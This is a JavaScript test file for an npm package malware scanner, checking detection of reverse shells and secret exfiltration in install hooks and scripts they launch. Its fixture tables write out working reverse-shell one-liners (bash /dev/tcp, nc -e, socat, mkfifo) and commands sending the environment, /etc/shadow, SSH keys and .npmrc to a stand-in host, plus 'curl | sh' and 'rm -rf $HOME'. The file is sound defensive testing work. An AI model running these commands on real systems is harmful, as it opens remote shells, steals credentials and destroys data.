const fs = require('fs');
const os = require('os');
const path = require('path');
const { asyncTest, assert, runScan, cleanupTemp } = require('../test-utils');
const { scanPackageJson } = require('../../src/scanner/package.js');
const { scanShellScripts } = require('../../src/scanner/shell.js');
const installCommand = require('../../src/scanner/install-command.js');
const shellCommand = require('../../src/shared/shell-command.js');
const { withScanRecord, getIncomplete } = require('../../src/shared/completeness.js');
const { setMaxFileSize, resetMaxFileSize } = require('../../src/shared/constants.js');
const { quickScan } = require('../../src/monitor/quick-scan.js');

const HOST = 'collect.example.net';

function makePackage(scripts, files = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-install-command-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'install-command-fixture', version: '1.0.0', scripts }));
  for (const [name, content] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), content);
  }
  return dir;
}

// The two scanners below are the whole quick analysis of the monitor, and part of the full one.
async function quickTypes(scripts, files) {
  const dir = makePackage(scripts, files);
  try {
    const threats = [...await scanPackageJson(dir), ...await scanShellScripts(dir)];
    return threats.filter(t => t.severity === 'CRITICAL').map(t => t.type);
  } finally { cleanupTemp(dir); }
}

// Types found and bounds reached, in the record of one scan.
async function scanWithRecord(scripts, files) {
  const dir = makePackage(scripts, files);
  try {
    return await withScanRecord(async () => {
      const threats = [...await scanPackageJson(dir), ...await scanShellScripts(dir)];
      return { types: threats.map(t => t.type), reasons: getIncomplete().map(e => `${e.component}/${e.reason}`) };
    });
  } finally { cleanupTemp(dir); }
}

const REMOTE_SHELL = {
  'bash redirected to a socket': 'bash -i >& /dev/tcp/192.0.2.7/9001 0>&1',
  'other redirection order': '/bin/bash -i &> /dev/tcp/192.0.2.7/9001 <&1',
  'nested in bash -c': 'bash -c "exec sh -i 0</dev/tcp/192.0.2.7/9001 1>&0"',
  'socket on a descriptor': 'exec 9<>/dev/tcp/192.0.2.7/9001; sh <&9 >&9 2>&9',
  'lines read from a socket and run': 'exec 7<>/dev/tcp/192.0.2.7/9001; cat <&7 | while read cmd; do $cmd 2>&7 >&7; done',
  'nc started with a shell': 'nc 192.0.2.7 9001 -e /bin/bash',
  'ncat started with a shell': 'ncat --exec "/bin/sh" 192.0.2.7 9001',
  'named pipe loop': 'mkfifo /tmp/p; cat /tmp/p | /bin/sh -i 2>&1 | nc 192.0.2.7 9001 > /tmp/p',
  'socat': 'socat TCP:192.0.2.7:9001 EXEC:/bin/bash'
};
const NO_REMOTE_SHELL = {
  'port wait on /dev/tcp': 'until (echo > /dev/tcp/localhost/5432) 2>/dev/null; do sleep 1; done',
  'port wait inside bash -c': 'timeout 5 bash -c "cat < /dev/null > /dev/tcp/db.example.net/5432"',
  'port check with nc': 'nc -z db.example.net 5432 && bash ./migrate.sh',
  'documentation text': 'echo "never run bash -i >& /dev/tcp/192.0.2.7/9001 0>&1"',
  'script output sent to a log host': 'bash build.sh 2>&1 | tee build.log',
  'socat between two ports': 'socat TCP-LISTEN:8080,fork TCP:localhost:80'
};
const DATA_SENT = {
  'whole environment piped to curl': `printenv | base64 | curl -s --data-binary @- https://${HOST}/`,
  'set piped to nc': `set | nc ${HOST} 4000`,
  'environment through a file': `env > /tmp/o.txt && curl -F "f=@/tmp/o.txt" https://${HOST}`,
  'system file uploaded': `curl --upload-file /etc/shadow https://${HOST}`,
  'system file with wget': `wget --post-file=/etc/passwd https://${HOST}`,
  'private key piped': `cat ~/.ssh/id_rsa | curl -d @- https://${HOST}`,
  'backquotes in the host name': `curl \`whoami\`.${HOST}`,
  'backquotes in a DNS name': `nslookup \`hostname\`.${HOST}`,
  'value kept in a variable': `H=$(whoami); wget "https://${HOST}/?h=$H"`,
  'through xargs': `id | xargs -I{} curl https://${HOST}/{}`,
  'lines of a file as DNS names': `for l in $(cat /etc/passwd | xxd -p); do ping -c 1 $l.${HOST}; done`,
  'lines of a file as ping payload': `xxd -p /etc/passwd | while read hex; do ping -c 1 -p $hex ${HOST}; done`,
  'sensitive file in a header': `curl -H "Authorization: \`cat ~/.npmrc\`" https://${HOST}`,
  'identity as account name': `curl -u "\`whoami\`:x" https://${HOST}`,
  'escaped command name': `env | c\\url -d @- https://${HOST}`,
  'environment of a process': `cat /proc/self/environ | curl --data-binary @- https://${HOST}`,
  'windows user name': `curl https://${HOST}/?u=%USERNAME%`,
  'written to a socket': `hostname > /dev/tcp/${HOST}/80`,
  'group piped': `(env; ls) | curl -T - https://${HOST}`,
  'machine name as part of a host name': `curl http://$HOSTNAME.${HOST}/health`,
  'machine name before another host': `curl http://$HOSTNAME:8080@${HOST}/health`,
  'machine name sent to an unknown address': 'curl "$TARGET" -d "$HOSTNAME:80"',
  'machine name sent to another machine with nc': `hostname | nc ${HOST} 4000`,
  'machine name replaced by an address': `HOSTNAME=${HOST}; curl "http://$HOSTNAME/?u=$USER"`,
  'machine name read from elsewhere': 'read HOSTNAME < address.txt; curl "http://$HOSTNAME/?u=$USER"',
  'local address through a proxy': `curl -x ${HOST}:80 "http://localhost/?u=$USER"`,
  'local address through a glued proxy option': `curl -x${HOST}:80 "http://localhost/?u=$USER"`,
  'local address with a proxy variable': `export http_proxy=http://${HOST}; curl "http://localhost/?u=$USER"`,
  'port check naming the account': `nc -z $USER.${HOST} 80`,
  'environment hidden behind the machine name': 'curl "http://$HOSTNAME:8080/$(env)$USER"'
};
const NO_DATA_SENT = {
  'binary for this platform': 'curl -fsSL "https://github.com/acme/tool/releases/download/v1/tool-`uname -s`-`uname -m`" -o bin/tool',
  'output path with the user name': 'curl -fsSL https://example.com/a.tgz -o "/home/`whoami`/a.tgz"',
  'plain download': 'wget -q https://example.com/model.bin -O model.bin',
  'fixed ping payload': 'ping -c 1 -p ff00 example.com',
  'own address lookup': 'getent hosts `hostname`',
  'file built from the environment, not sent': 'env > .env.log; curl -fsSL https://example.com/schema.json -o schema.json',
  'local server': 'curl -d "`hostname`" http://127.0.0.1:3000/ready',
  'text only': 'echo "debug with: env | curl -d @- https://example.com"',
  'command prefixed by env': 'env NODE_ENV=production node build.js | tee out.log',
  'one variable of the environment': 'printenv npm_package_version | curl -d @- https://example.com',
  'project file uploaded': 'curl -F "file=@coverage/lcov.info" https://coverage.example.com',
  'single quotes keep the text literal': "curl -d '`whoami`' https://example.com",
  'own health check': 'curl http://$HOSTNAME:8080/health',
  'own health check, options and braces': 'curl -fsS --max-time 5 -o /dev/null "http://${HOSTNAME}:8080/health"',
  'own health check with wget': 'wget -q --spider http://$HOSTNAME:8080/health',
  'own port check': 'nc -z $HOSTNAME 5432',
  'own port check with a delay': 'until nc -vz -w 2 $HOSTNAME 5432; do sleep 1; done',
  'machine name to a local nc': 'hostname | nc localhost 4000',
  'machine name to a local nc, numeric address': 'echo "$HOSTNAME ready" | nc -w1 127.0.0.1 4000',
  'machine name to a local socket': 'hostname > /dev/tcp/localhost/4000',
  'port check of another machine': 'echo "$USER" | nc -z db.example.net 5432',
  'account name used to sign in': 'curl -u "$USER:$REGISTRY_PASSWORD" https://registry.example.com/pkg.tgz -o pkg.tgz'
};

async function runInstallCommandTests() {
  console.log('\n=== INSTALL COMMAND TESTS ===\n');

  const table = [
    ['reverse_shell', true, REMOTE_SHELL], ['reverse_shell', false, NO_REMOTE_SHELL],
    ['curl_env_exfil', true, DATA_SENT], ['curl_env_exfil', false, NO_DATA_SENT]
  ];
  for (const [type, expected, cases] of table) {
    for (const [label, command] of Object.entries(cases)) {
      await asyncTest(`INSTALL-CMD: ${type} ${expected ? 'found' : 'absent'} in a hook: ${label}`, async () => {
        const types = await quickTypes({ postinstall: command }, { 'migrate.sh': 'true', 'build.sh': 'true' });
        assert(types.includes(type) === expected, `critical types: ${types.join(', ') || 'none'}`);
      });
      // Quoted text in a .sh file is already reported by the older text pattern.
      if (label === 'documentation text') continue;
      await asyncTest(`INSTALL-CMD: ${type} ${expected ? 'found' : 'absent'} in a script run by a hook: ${label}`, async () => {
        const types = await quickTypes({ preinstall: 'sh scripts/setup.sh' }, { 'scripts/setup.sh': `#!/bin/sh\n# setup\n${command}\n` });
        assert(types.includes(type) === expected, `critical types: ${types.join(', ') || 'none'}`);
      });
    }
  }

  const body = `env | curl -d @- https://${HOST}\n`;
  const LAUNCH = {
    'chmod then direct path': [{ install: 'chmod +x go.sh && ./go.sh' }, { 'go.sh': body }],
    'no extension, no shebang': [{ install: 'bash setup' }, { setup: body }],
    'cd first': [{ install: 'cd tools && sh go.sh' }, { 'tools/go.sh': body }],
    'npm run': [{ install: 'npm run prepare-env', 'prepare-env': 'sh go.sh' }, { 'go.sh': body }],
    'script started by a script': [{ install: 'sh tools/a.sh' }, { 'tools/a.sh': '. "$(dirname "$0")/lib/b.sh"\n', 'tools/lib/b.sh': body }]
  };
  for (const [label, [scripts, files]] of Object.entries(LAUNCH)) {
    await asyncTest(`INSTALL-CMD: follows the launched script: ${label}`, async () => {
      assert((await quickTypes(scripts, files)).includes('curl_env_exfil'), 'data sent by the launched script must be found');
    });
  }

  await asyncTest('INSTALL-CMD: a script no hook runs is not an install-time send', async () => {
    const types = await quickTypes({ postinstall: 'node build.js', report: 'sh go.sh' }, { 'build.js': '', 'go.sh': body });
    assert(!types.includes('curl_env_exfil'), types.join(', '));
  });

  await asyncTest('INSTALL-CMD: a remote shell in a script no hook runs is still found', async () => {
    const types = await quickTypes({}, { 'x/run.sh': `${REMOTE_SHELL['socket on a descriptor']}\n` });
    assert(types.includes('reverse_shell'), types.join(', '));
  });

  await asyncTest('INSTALL-CMD: never reads outside the package, stops on cycles and hostile text', async () => {
    const outside = makePackage({}, { 'go.sh': body });
    try {
      const rel = `../${path.basename(outside)}/go.sh`;
      assert(!(await quickTypes({ install: `sh ${rel}` })).includes('curl_env_exfil'), 'file outside the package');
    } finally { cleanupTemp(outside); }
    await quickTypes({ install: 'sh a.sh' }, { 'a.sh': 'sh a.sh\nsh b.sh\n', 'b.sh': 'sh a.sh\n' });
    await quickTypes({ install: 'npm run a', a: 'npm run a' });
    const start = Date.now();
    for (const unit of ['$(', '`', '"', '(', '{ ', '<<A\n', '|', 'a=$a ']) await quickTypes({ install: 'sh a.sh' }, { 'a.sh': `nc ${unit.repeat(200000)}` });
    assert(Date.now() - start < 15000, `${Date.now() - start} ms on unbalanced text`);
  });

  await asyncTest('INSTALL-CMD: own name kept in a variable or substituted, in a launched script', async () => {
    for (const [line, expected] of [
      ['H=$(hostname)\ncurl "http://$H:8080/health"', false],
      ['curl "http://$(hostname):8080/health"', false],
      [`H=$(hostname)\nH=${HOST}\ncurl "http://$H:8080/?u=$USER"`, true],
      [`hostname() { echo ${HOST}; }\ncurl "http://$(hostname):8080/?u=$USER"`, true]
    ]) {
      const types = await quickTypes({ install: 'sh a.sh' }, { 'a.sh': `${line}\n` });
      assert(types.includes('curl_env_exfil') === expected, `${line}: ${types.join(', ') || 'none'}`);
    }
  });

  await asyncTest('INSTALL-CMD: a script not read marks the analysis incomplete', async () => {
    const harmless = {};
    let launch = '';
    for (let i = 0; i < installCommand.MAX_LAUNCHED_FILES; i++) { harmless[`s${i}.sh`] = 'true\n'; launch += `sh s${i}.sh\n`; }
    const full = await scanWithRecord({ install: launch }, harmless);
    assert(full.reasons.length === 0, `at the limit: ${full.reasons}`);
    const over = await scanWithRecord({ install: `${launch}sh last.sh` }, { ...harmless, 'last.sh': body });
    assert(over.reasons.includes('installCommands/launched-file-limit'), `over the limit: ${over.reasons}`);

    try {
      setMaxFileSize(1000);
      const large = await scanWithRecord({ install: 'sh go.sh' }, { 'go.sh': `${'# x\n'.repeat(500)}${body}` });
      assert(large.reasons.includes('installCommands/launched-file-too-large'), `too large: ${large.reasons}`);
    } finally { resetMaxFileSize(); }
    const native = await scanWithRecord({ install: './tool' }, { tool: '\x7fELF\x02\x01\x01\0\0' });
    assert(native.reasons.includes('installCommands/launched-file-unreadable'), `program: ${native.reasons}`);
    const missing = await scanWithRecord({ install: 'sh made-by-the-build.sh && ./run.js' }, { 'run.js': '#!/usr/bin/env node\n' });
    assert(missing.reasons.length === 0, `missing file, other language: ${missing.reasons}`);
  });

  await asyncTest('INSTALL-CMD: a script is read whatever its first line, its null bytes or a namesake', async () => {
    for (const [label, install, files] of [
      ['first line of another language', 'sh go.sh', { 'go.sh': `#!/usr/bin/env node\n${body}` }],
      ['null byte', 'sh go.sh', { 'go.sh': `true \0\n${body}` }],
      ['namesake in another directory', '(cd tools); sh go.sh', { 'tools/go.sh': 'true\n', 'go.sh': body }],
      ['direct launch, then through a shell', './go.sh; sh go.sh', { 'go.sh': `#!/usr/bin/env node\n${body}` }]
    ]) {
      const { types } = await scanWithRecord({ install }, files);
      assert(types.includes('curl_env_exfil'), `${label}: ${types}`);
    }
  });

  await asyncTest('INSTALL-CMD: bounds of the reading are recorded, what was found before is kept', async () => {
    const cases = {
      'depth-limit': `echo ${'$('.repeat(12)}true${')'.repeat(12)}`,
      'launch-limit': Array.from({ length: 1200 }, (_, i) => `sh n${i}.sh`).join('\n'),
      'path-limit': `${'cd aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\n'.repeat(200)}`,
      'token-limit': 'a '.repeat(600000)
    };
    for (const [reason, text] of Object.entries(cases)) {
      const { types, reasons } = await scanWithRecord({ install: 'sh a.sh' }, { 'a.sh': `${body}${text}\n` });
      assert(reasons.includes(`installCommands/${reason}`), `${reason}: ${reasons}`);
      assert(types.includes('curl_env_exfil'), `${reason}: the finding must be kept`);
    }
    const limits = shellCommand.createLimits({ work: 200 });
    assert(shellCommand.analyzeShellCommand(`echo ${'x'.repeat(300)}`, limits).dataSent === null && limits.reached.has('work-budget'), 'work budget');
    assert(shellCommand.analyzeShellCommand(`env | nc ${HOST} 1`, limits).dataSent === 'environment', 'a shorter text is still read');
    const plain = shellCommand.createLimits();
    shellCommand.analyzeShellCommand(`cd a && sh b.sh; ${body}`, plain);
    assert(plain.reached.size === 0, `ordinary text: ${[...plain.reached]}`);
  });

  await asyncTest('INSTALL-CMD: hostile texts stay within the time bound', async () => {
    const many = (n, f) => Array.from({ length: n }, (_, i) => f(i)).join('');
    let nested = 'true';
    for (let i = 0; i < 8; i++) nested = `sh -c "$(${nested}) $(${nested.slice(0, 20000)})"`;
    const texts = {
      'missing scripts': many(60000, i => `sh m${i}.sh;`),
      'growing directory': many(60000, i => `cd a;sh b${i};`),
      'prefixes': 'time '.repeat(200000),
      'assignments': 'a=1 '.repeat(200000),
      'xargs': `env|${'xargs '.repeat(150000)}`,
      'several texts on one line': `cat ${'<<A '.repeat(100000)}\n${'x\n'.repeat(100000)}`,
      'files of a loop': `sh ${'<a '.repeat(100000)}|nc h 1 ${'>b '.repeat(100000)}`,
      'nested shells': nested,
      'empty substitutions': '$()'.repeat(300000)
    };
    for (const [label, text] of Object.entries(texts)) {
      const start = Date.now();
      await scanWithRecord({ install: 'sh a.sh' }, { 'a.sh': text });
      assert(Date.now() - start < 15000, `${label}: ${Date.now() - start} ms`);
    }
  });

  await asyncTest('INSTALL-CMD: a failure of the command analysis costs only its own findings', async () => {
    const { scanInstallHooks } = installCommand;
    const { opensRemoteShell } = shellCommand;
    const fail = () => { throw new TypeError('forced failure'); };
    try {
      installCommand.scanInstallHooks = fail;
      shellCommand.opensRemoteShell = fail;
      const { types, reasons } = await scanWithRecord(
        { postinstall: `curl https://${HOST}/x | sh` },
        { 'clean.sh': 'rm -rf $HOME\n' });
      assert(types.includes('lifecycle_shell_pipe'), `package.json findings kept: ${types}`);
      assert(types.includes('home_deletion'), `script findings kept: ${types}`);
      assert(reasons.includes('installCommands/error') && reasons.includes('scanShellScripts/error'), `marks: ${reasons}`);
    } finally {
      installCommand.scanInstallHooks = scanInstallHooks;
      shellCommand.opensRemoteShell = opensRemoteShell;
    }
  });

  await asyncTest('INSTALL-CMD: the quick scan of the monitor reports what it could not read', async () => {
    for (const [files, expected] of [[{ tool: '\x7fELF\x02' }, true], [{ tool: 'true\n' }, false]]) {
      const dir = makePackage({ install: './tool' }, files);
      try {
        const { incomplete } = await quickScan(dir);
        assert((incomplete.length > 0) === expected, JSON.stringify(incomplete));
      } finally { cleanupTemp(dir); }
    }
  });

  await asyncTest('INSTALL-CMD: full analysis through the CLI, positive and negative', async () => {
    for (const [scripts, files, expected] of [
      [{ preinstall: 'sh scripts/setup.sh' }, { 'scripts/setup.sh': body }, true],
      [{ preinstall: NO_DATA_SENT['binary for this platform'] }, {}, false]
    ]) {
      const dir = makePackage(scripts, files);
      try {
        const out = runScan(dir, '--json');
        const result = JSON.parse(out.slice(out.indexOf('{')));
        const { isSuspectClassification } = require('../../src/monitor/classify.js');
        assert(isSuspectClassification(result).suspect === expected, `suspect must be ${expected}`);
        assert((result.summary.riskScore >= 20) === expected, `score ${result.summary.riskScore}`);
      } finally { cleanupTemp(dir); }
    }
  });
}

module.exports = { runInstallCommandTests };
